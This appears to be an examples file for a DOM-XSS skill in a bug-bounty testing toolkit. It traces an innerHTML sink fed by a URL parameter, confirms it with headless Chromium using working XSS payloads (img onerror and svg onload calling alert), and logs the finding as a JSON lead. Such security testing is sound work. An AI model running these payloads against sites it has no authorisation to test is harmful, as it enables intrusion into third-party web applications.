# dom-xss — Examples

Input: `outputs/recon/target.com/js-analysis.json` (dom_sinks) + `js-files.txt`.

## Example 1 — Trace a sink in a beautified bundle

```bash
D=target.com
SCRATCH=/tmp/js-$D
rg -n 'innerHTML' $SCRATCH/app.pretty.js | head
# at line N: element.innerHTML = new URLSearchParams(location.search).get('msg')
# -> source: location.search param 'msg', sink: innerHTML, no sanitizer -> candidate
```

## Example 2 — Live confirmation

```bash
URL='https://app.target.com/dashboard?msg='
chromium --headless --disable-gpu --screenshot=outputs/vulns/$D/dom-poc.png \
  --window-size=1440,900 "${URL}%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E" 2>/dev/null
# hash source variant:
chromium --headless --screenshot=outputs/vulns/$D/dom-poc2.png \
  'https://app.target.com/#<svg onload=alert(document.domain)>' 2>/dev/null
```

## Example 3 — Lead entry

```json
{ "file": "app.js:innerHTML", "source": "URLSearchParams(location.search).get('msg')",
  "sink": "innerHTML", "payload": "<img src=x onerror=alert(document.domain)>",
  "proof": "executed in headless chromium, screenshot dom-poc.png", "severity_hint": "high" }
```

Log to `dom-xss-leads.json` + `notes/session-<date>.md`.
